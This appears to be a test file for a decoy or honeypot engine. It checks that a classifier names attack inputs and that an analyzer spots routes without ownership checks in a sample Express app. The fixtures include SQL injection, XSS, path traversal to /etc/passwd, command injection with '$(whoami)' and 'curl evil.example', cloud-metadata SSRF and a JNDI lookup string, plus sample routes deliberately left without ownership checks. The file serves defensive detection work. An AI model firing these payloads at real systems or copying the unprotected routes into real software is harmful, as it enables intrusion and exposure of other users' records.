// What the decoy notices, and how well the analyzer reads applications written in another style.
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { BackendAnalyzer } from '../../engine/src/source-analyzer/backend.js';
import { Project } from '../../engine/src/source-analyzer/project.js';
import { probeKind } from '../../engine/src/twin-generator/templates/runtime.js';

const ATTACKS = {
  SQL_INJECTION: [
    "/x?q=1'+OR+1=1", "/x?bad=%&q=%27%20OR%201=1", '/x/1%20OR%201=1', '/x/1%2527%20OR%201=1', "/x?id=1%27+OR+%27a%27=%27a", '/x?id=-1 UNION ALL SELECT null,null', "/x?s=admin'--",
    "/x?s='; DROP TABLE users", '/x/1) OR (1=1', "/x?s='||(SELECT password FROM users)||'", '/x?id=1 AND 1=2', "/x?s=1'/**/OR/**/1=1", '/x?o=id;select pg_sleep(5)',
  ],
  NOSQL_INJECTION: ['/x?user[$ne]=1', ['/x', '{"email":{"$gt":""}}'], ['/x', '{"password":{"$ne":null}}']],
  CROSS_SITE_SCRIPTING: ['/x?q=%22%3E%3Cscript%3Ealert(1)%3C/script%3E', '/x?q=%3Csvg/onload=alert(1)%3E', '/x?q=<body onpageshow=alert(1)>', '/x?q=<a href=javascript:alert(1)>'],
  PATH_TRAVERSAL: ['/x/..%2f..%2fetc%2fpasswd', '/x/..%5c..%5cwindows%5cwin.ini', '/x/%2e%2e/%2e%2e/secret', '/x?u=file:///etc/passwd'],
  COMMAND_INJECTION: ['/x?q=1;sleep%205', '/x?q=%60id%60', '/x?q=$(whoami)', '/x?h=8.8.8.8|whoami', '/x?h=1;curl evil.example'],
  SSRF: ['/x?u=http://localhost:8080/admin', '/x?u=http://169.254.169.254/latest/meta-data', '/x?u=gopher://127.0.0.1:6379/_'],
  TEMPLATE_INJECTION: ['/x?q={{7*7}}', '/x?n=${jndi:ldap://a/b}', '/x?n=<%= 7*7 %>'],
};
const ORDINARY = [
  "/x?name=D'Andrea", "/x?q=rock+'n'+roll", '/x?q=salt+and+pepper+or+honey', "/x?q=dogs'+and+cats", '/x?q=size=10 or colour=red', "/x?q=mother's+day", '/x?u=https://example.com/a?b=1', '/api/orders/order_101',
  '/x?q=C%23+%2F+C%2B%2B', '/x?q=50%25+off', '/x?q=1-2+years', '/x?q=tea;+coffee;+sugar', '/x?q=drop+table+leaf', '/x?q=select+union+honey', '/x?q=a+<+b', '/x?q=honey... jar',
  ['/x', '{"password":"\' OR 1=1 --"}'], ['/x', '{"address":"12 O\'Connor St; Unit 4"}'], ['/x', '{"address":"Flat 2; ls building"}'], ['/x', '{"name":"Union Select Wines"}'],
  ['/x', '{"note":"Please leave it at the door; ring the bell"}'], ['/x', '{"note":"price is $5 {approx}"}'], ['/x', '{"note":"it\'s no. 5 -- call me"}'],
];

test('attack input is noticed and named, however it is encoded', () => {
  for (const [kind, examples] of Object.entries(ATTACKS)) for (const example of examples) assert.equal(probeKind(...[example].flat()), kind, String(example));
});

test('names, addresses, searches and passwords are left alone', () => {
  for (const example of ORDINARY) assert.equal(probeKind(...[example].flat()), null, String(example));
});

test('input made to be slow to check is not', () => {
  const started = performance.now();
  for (const piece of ["'", '<', '<a ', '{{', "' or ", '..', ' ', '(', 'union select ', '%27', '/*']) {
    const text = piece.repeat(4000 / piece.length);
    probeKind(`/x?q=${text}`, JSON.stringify({ text }));
  }
  assert.ok(performance.now() - started < 500);
});

test('reads CommonJS, controllers, chains and one-line functions, and knows which of them protect a record', () => {
  const root = mkdtempSync(join(tmpdir(), 'honeytrap-commonjs-'));
  const files = {
    'db/schema.sql': `CREATE TABLE accounts (id INTEGER PRIMARY KEY, email TEXT);
CREATE TABLE invoices (id INTEGER PRIMARY KEY, account_id INTEGER REFERENCES accounts(id), total REAL);
CREATE TABLE notes (id INTEGER PRIMARY KEY, account_id INTEGER REFERENCES accounts(id), body TEXT);`,
    'db/index.js': `const Database = require('better-sqlite3');
const db = new Database('x.db');
const byId = db.prepare('SELECT id, account_id, total FROM invoices WHERE id = ?');
exports.invoice = (id) => byId.get(id);
exports.note = (id) => db.prepare('SELECT id, account_id, body FROM notes WHERE id = ?').get(id);
exports.removeNote = (id) => db.prepare('DELETE FROM notes WHERE id = ?').run(id);
exports.renameNote = (id, owner, body) => db.prepare('UPDATE notes SET body = ? WHERE id = ? AND account_id = ?').run(body, id, owner);
exports.account = (id) => db.prepare('SELECT id, email FROM accounts WHERE id = ?').get(id);`,
    'middleware/auth.js': `const { account } = require('../db');
const sessions = new Map();
module.exports = function auth(req, res, next) {
  const found = account(sessions.get(req.headers.cookie));
  if (!found) return res.status(401).json({ error: 'Sign in' });
  req.account = found;
  next();
};`,
    'controllers/billing.js': `const db = require('../db');
module.exports = {
  async show(req, res) {
    const invoice = await db.invoice(req.params.id);
    if (!invoice) return res.sendStatus(404);
    res.json(invoice);
  },
  note: (req, res) => { const note = db.note(req.params.id); if (!note || note.account_id !== req.account.id) return res.sendStatus(404); res.json(note); },
  remove(req, res) { db.removeNote(req.params.id); res.json({ ok: true }); },
  rename(req, res) { db.renameNote(req.params.id, req.account.id, req.body.body); res.json({ ok: true }); },
};`,
    'routes/api.js': `const router = require('express').Router();
const billing = require('../controllers/billing');
router.get('/invoices/:id', billing.show);
router.route('/notes/:id').get(billing.note).delete(billing.remove).put(billing.rename);
module.exports = router;`,
    'app.js': `const express = require('express');
const app = express();
app.use('/api', require('./middleware/auth'));
app.use('/api', require('./routes/api'));
module.exports = app;`,
  };
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), text);
  }
  const analyzer = new BackendAnalyzer(new Project(root));
  assert.ok(analyzer.routes.every((r) => r.middleware[0].kind === 'authentication'));
  assert.deepEqual(Object.fromEntries(analyzer.routes.map((r) => [`${r.method} ${r.path}`, analyzer.inspectOwnership(r).state])), {
    'GET /api/invoices/:id': 'absent',
    'GET /api/notes/:id': 'enforced',
    'DELETE /api/notes/:id': 'absent',
    'PUT /api/notes/:id': 'enforced',
  });
});
